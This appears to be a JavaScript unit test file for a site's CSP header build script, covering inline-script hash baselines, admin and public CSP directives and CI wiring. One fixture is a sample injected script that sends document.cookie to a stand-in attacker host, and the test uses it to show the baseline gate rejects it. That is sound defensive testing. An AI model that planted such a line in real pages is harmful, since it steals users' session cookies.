/**
 * @fileoverview Unit tests for build-security-headers logic
 * Run: node scripts/build-security-headers.test.js
 */

const fs = require("fs");
const os = require("os");
const path = require("path");
const { execFileSync } = require("child_process");
const headers = require("./build-security-headers.js");
const { extractInlineScripts, sha256Base64, findUnapprovedHashes, allPages } = headers;

const ROOT = path.join(__dirname, "..");

let passed = 0;
let failed = 0;

function eq(actual, expected, label) {
  const a = JSON.stringify(actual);
  const e = JSON.stringify(expected);
  if (a === e) {
    passed++;
  } else {
    failed++;
    console.error(`  ✗ ${label}\n      expected ${e}\n      got      ${a}`);
  }
}

console.log("Testing extractInlineScripts()...");

// Test cases
eq(
  extractInlineScripts('<script>console.log("hello");</script>'),
  ['console.log("hello");'],
  "Extracts basic inline script"
);

eq(
  extractInlineScripts('<script type="text/javascript">alert(1);</script>'),
  ["alert(1);"],
  "Extracts inline script with type attribute"
);

eq(
  extractInlineScripts('<script src="app.js"></script>'),
  [],
  "Ignores external scripts (with src)"
);

eq(
  extractInlineScripts(
    '<script type="application/ld+json">{"@context": "https://schema.org"}</script>'
  ),
  [],
  "Ignores JSON-LD scripts"
);

eq(
  extractInlineScripts(
    '<script type="application/ld+json" >{"@context": "https://schema.org"}</script>'
  ),
  [],
  "Ignores JSON-LD scripts with extra space"
);

eq(
  extractInlineScripts(
    '<script type="application/ld+json"\n>{"@context": "https://schema.org"}</script>'
  ),
  [],
  "Ignores JSON-LD scripts with newline before bracket"
);

eq(
  extractInlineScripts(
    '<script type=\'application/ld+json\'>{"@context": "https://schema.org"}</script>'
  ),
  [],
  "Ignores JSON-LD scripts with single quotes"
);

eq(
  extractInlineScripts("<script>let a = 1;</script>\n<p>HTML</p>\n<script>let b = 2;</script>"),
  ["let a = 1;", "let b = 2;"],
  "Extracts multiple inline scripts"
);

eq(
  extractInlineScripts('<script defer src="app.js"></script>'),
  [],
  "Ignores external scripts with other attributes"
);

eq(
  extractInlineScripts('<script type="module">import "app.js";</script>'),
  ['import "app.js";'],
  "Extracts inline module script"
);

eq(
  extractInlineScripts('<script id="test" class="foo">console.log("hello");</script>'),
  ['console.log("hello");'],
  "Extracts inline script with id and class attributes"
);

function assert(condition, label) {
  if (condition) {
    passed++;
  } else {
    failed++;
    console.error(`  \u2717 ${label}`);
  }
}

/* ---------- the baseline gate (audit C-4 / H-13) ----------
   The generator used to hash whatever inline scripts it found and emit them
   in the CSP, so anything that reached a page -- including CMS text
   interpolated into the Tawk.to snippet -- was allowlisted by the policy
   meant to contain it. These tests prove the gate that stops that. */
console.log("\nTesting the inline-script baseline gate...");

const baseline = headers.readBaseline();

assert(Object.keys(baseline).length > 0, "the committed baseline lists at least one hash");
assert(
  Object.keys(baseline).every((h) => /^sha256-[A-Za-z0-9+/]+=*$/.test(h)),
  "every baseline key is a sha256-<base64> hash"
);

// Every inline script actually on the site today is approved.
const pages = allPages();
assert(
  pages.some((page) => /^products\//.test(page)),
  "allPages() globs the generated product pages, not just one of them"
);
const livePageScripts = {};
pages.forEach((page) => {
  livePageScripts[page] = extractInlineScripts(fs.readFileSync(path.join(ROOT, page), "utf8"));
});
assert(
  findUnapprovedHashes(livePageScripts, baseline).length === 0,
  "every inline script currently on the site is in the baseline"
);

// A NEW inline script is not.
const injected = { "fake-page.html": ['fetch("https://evil.example/?c=" + document.cookie);'] };
const unapproved = findUnapprovedHashes(injected, baseline);
assert(unapproved.length === 1, "an unrecognised inline script is reported as unapproved");
assert(
  unapproved.length === 1 &&
    unapproved[0].hash === "sha256-" + sha256Base64(injected["fake-page.html"][0]),
  "the report names the offending script's own hash"
);
assert(
  findUnapprovedHashes(injected, Object.assign({}, baseline, { [unapproved[0].hash]: {} }))
    .length === 0,
  "the same script passes once its hash is added to the baseline"
);

/* End to end: hand the build a page carrying a brand-new inline script and
   prove `node scripts/build-security-headers.js` refuses to run. The check
   happens before anything is written, so _headers/netlify.toml
   are untouched by the failed run -- asserted here too.

   The probe lives in a temp directory, NOT under products/. The unit suites
   run in a parallel pool (scripts/run-unit-tests.js), and a stray
   products/__*.html is counted as a 20th PDP by every suite that globs that
   folder -- global-search.test.js was the one that flaked. The build script
   picks the probe up through SECURITY_HEADERS_EXTRA_PAGES instead. */
const probeDir = fs.mkdtempSync(path.join(os.tmpdir(), "csp-baseline-probe-"));
const tempPage = path.join(probeDir, "__csp-baseline-test.html");
const outputs = ["_headers", "_redirects"].map((f) => ({
  file: f,
  before: fs.readFileSync(path.join(ROOT, f), "utf8")
}));
let exitCode = 0;
let output;
try {
  fs.writeFileSync(
    tempPage,
    "<!DOCTYPE html>\n<html><head><title>t</title></head><body>\n" +
      '<script>window.__cspBaselineProbe = "not in the baseline";</script>\n' +
      "</body></html>\n"
  );

  // The hook itself: with the variable set, the probe joins the checked set;
  // without it, the checked set is exactly the site tree.
  process.env.SECURITY_HEADERS_EXTRA_PAGES = tempPage;
  try {
    assert(
      allPages().indexOf(tempPage) !== -1,
      "SECURITY_HEADERS_EXTRA_PAGES adds the probe page to the checked set"
    );
  } finally {
    delete process.env.SECURITY_HEADERS_EXTRA_PAGES;
  }
  assert(
    allPages().indexOf(tempPage) === -1,
    "without SECURITY_HEADERS_EXTRA_PAGES the probe page is not checked"
  );

  try {
    output = execFileSync("node", [path.join(__dirname, "build-security-headers.js")], {
      cwd: ROOT,
      encoding: "utf8",
      env: Object.assign({}, process.env, { SECURITY_HEADERS_EXTRA_PAGES: tempPage }),
      stdio: ["ignore", "pipe", "pipe"]
    });
  } catch (e) {
    exitCode = typeof e.status === "number" ? e.status : -1;
    output = String(e.stdout || "") + String(e.stderr || "");
  }
} finally {
  fs.rmSync(probeDir, { recursive: true, force: true });
}

assert(exitCode === 1, "build-security-headers.js exits 1 when a page carries a new inline script");
assert(
  output.indexOf("not in the approved baseline") !== -1,
  "the failure explains that the script is not in the approved baseline"
);
assert(
  output.indexOf("__csp-baseline-test.html") !== -1,
  "the failure names the page the new script is on"
);
assert(
  output.indexOf("inline-script-hashes.json") !== -1,
  "the failure says where an approved hash would go"
);
outputs.forEach((o) => {
  assert(
    fs.readFileSync(path.join(ROOT, o.file), "utf8") === o.before,
    o.file + " is left untouched by the refused build"
  );
});

/* ---------- /admin/* vs public /* CSP directives for HEIC decoding ----------
   Sveltia CMS decodes HEIC uploads via @discourse/heic@1.0.0 (WebAssembly)
   inside a blob: module Web Worker. /admin/* must allow 'wasm-unsafe-eval'
   in script-src and `worker-src 'self' blob:` while keeping 'unsafe-eval'
   blocked and leaving the public /* policy untouched. */
console.log("\nTesting /admin/* and public /* CSP directives...");

function parseCspDirectives(csp) {
  const map = {};
  csp.split(";").forEach((part) => {
    const trimmed = part.trim();
    if (!trimmed) return;
    const tokens = trimmed.split(/\s+/);
    map[tokens[0]] = tokens.slice(1);
  });
  return map;
}

function extractHeadersCsp(headersText, routePattern) {
  const match = headersText.match(
    new RegExp(
      routePattern + "\\s*\\n(?:[ \\t]+[^\\n]*\\n)*?[ \\t]+Content-Security-Policy:\\s*(.+)"
    )
  );
  return match ? match[1].trim() : null;
}

const headersText = fs.readFileSync(path.join(ROOT, "_headers"), "utf8");
const redirectsText = fs.readFileSync(path.join(ROOT, "_redirects"), "utf8");

assert(!fs.existsSync(path.join(ROOT, "netlify.toml")), "retired netlify.toml is absent");
assert(
  /\/admin\/\*\s*\n(?:[ \t]+[^\n]*\n)*?[ \t]+!\s*Content-Security-Policy\b/m.test(headersText),
  "_headers /admin/* detaches inherited Content-Security-Policy"
);
assert(
  /\/admin\/\*\s*\n(?:[ \t]+[^\n]*\n)*?[ \t]+!\s*Referrer-Policy\b/m.test(headersText),
  "_headers /admin/* detaches inherited Referrer-Policy"
);
assert(
  !/\s404(\s|$)/m.test(
    redirectsText
      .split(/\r?\n/)
      .filter((l) => l.trim() && !l.trim().startsWith("#"))
      .join("\n")
  ),
  "_redirects contains no 404 status rules"
);

const adminCspSources = [
  { name: "_headers", value: extractHeadersCsp(headersText, "\\/admin\\/\\*") }
];

adminCspSources.forEach(({ name, value }) => {
  assert(typeof value === "string" && value.length > 0, `${name} defines a /admin/* CSP`);
  const directives = value ? parseCspDirectives(value) : {};
  const scriptSrc = directives["script-src"] || [];
  const workerSrc = directives["worker-src"] || [];
  assert(scriptSrc[0] === "'self'", `${name} /admin/* script-src keeps 'self' first`);
  assert(
    scriptSrc.includes("'wasm-unsafe-eval'"),
    `${name} /admin/* script-src allows 'wasm-unsafe-eval' for @discourse/heic`
  );
  assert(
    !scriptSrc.includes("'unsafe-eval'") && !(value || "").includes("'unsafe-eval'"),
    `${name} /admin/* CSP omits 'unsafe-eval'`
  );
  assert(
    workerSrc.includes("'self'") && workerSrc.includes("blob:"),
    `${name} /admin/* CSP sets worker-src 'self' blob:`
  );
});

const publicCspSources = [{ name: "_headers", value: extractHeadersCsp(headersText, "^\\/\\*") }];

publicCspSources.forEach(({ name, value }) => {
  assert(typeof value === "string" && value.length > 0, `${name} defines a public /* CSP`);
  const directives = value ? parseCspDirectives(value) : {};
  const workerSrc = directives["worker-src"] || [];
  const scriptSrc = directives["script-src"] || [];
  assert(
    !(value || "").includes("'wasm-unsafe-eval'"),
    `${name} public /* CSP does not allow 'wasm-unsafe-eval'`
  );
  assert(
    !workerSrc.includes("blob:") && !scriptSrc.includes("blob:"),
    `${name} public /* CSP does not allow blob: workers`
  );
});

// Verify .github/workflows/cms-publish.yml and shared cms-compile.js invoke build-security-headers.js in both QA and compile steps
console.log("\nTesting cms-publish.yml workflow wiring...");
{
  const workflow = fs.readFileSync(path.join(ROOT, ".github/workflows/cms-publish.yml"), "utf8");
  const cmsCompile = fs.readFileSync(path.join(ROOT, "scripts/cms-compile.js"), "utf8");
  const workflowCode = workflow
    .split("\n")
    .filter((line) => !/^\s*#/.test(line))
    .join("\n");
  const occurrences = workflowCode.match(/node scripts\/build-security-headers\.js/g) || [];
  eq(
    occurrences.length,
    1,
    "cms-publish.yml must invoke node scripts/build-security-headers.js in per-branch QA"
  );
  assert(
    /node scripts\/build-site-data\.js &&\s*\n\s*node scripts\/build-security-headers\.js &&\s*\n\s*node scripts\/qa-check\.js/.test(
      workflowCode
    ),
    "Per-branch QA must run build-security-headers.js immediately after build-site-data.js and before qa-check.js"
  );
  assert(
    /Compile Data & Run Sanity Gates[\s\S]*?node scripts\/cms-compile\.js --base-head "\$BASE_HEAD"[\s\S]*?node scripts\/smoke-test\.js[\s\S]*?npm test/.test(
      workflowCode
    ) &&
      /scripts\/build-site-data\.js[\s\S]*?scripts\/build-security-headers\.js[\s\S]*?"add", "-A"/.test(
        cmsCompile
      ),
    "Final compile step must invoke shared scripts/cms-compile.js running build-security-headers.js immediately after build-site-data.js and before git add -A, smoke-test.js, and npm test"
  );
}

const committedHeaders = fs.readFileSync(path.join(ROOT, "_headers"), "utf8");
assert(
  /\/assets\/img-optimized\/\*\s*\n\s*Cache-Control:\s*public, max-age=31536000, immutable/.test(
    committedHeaders
  ),
  "_headers serves /assets/img-optimized/* with immutable Cache-Control"
);
assert(
  /\/assets\/css\/\*\s*\n\s*Cache-Control:\s*public, max-age=0, must-revalidate/.test(
    committedHeaders
  ),
  "_headers serves /assets/css/* with must-revalidate Cache-Control"
);
assert(
  /\/sw\.js\s*\n\s*Cache-Control:\s*public, max-age=0, must-revalidate/.test(committedHeaders),
  "_headers serves /sw.js with must-revalidate Cache-Control"
);

console.log("\nTesting retired Netlify exports are absent...");
assert(!Object.hasOwn(headers, "API_PREFIX"), "build-security-headers does not export API_PREFIX");
assert(
  !Object.hasOwn(headers, "BLOCKED_PATHS"),
  "build-security-headers does not export BLOCKED_PATHS"
);
assert(
  !Object.hasOwn(headers, "analyticsProxyRules"),
  "build-security-headers does not export analyticsProxyRules"
);
assert(
  typeof headers.journalEnabled === "function",
  "build-security-headers still exports journalEnabled"
);

if (failed > 0) {
  console.error(`\n${failed} test(s) failed.`);
  process.exit(1);
} else {
  console.log(`\nAll ${passed} test(s) passed.`);
}
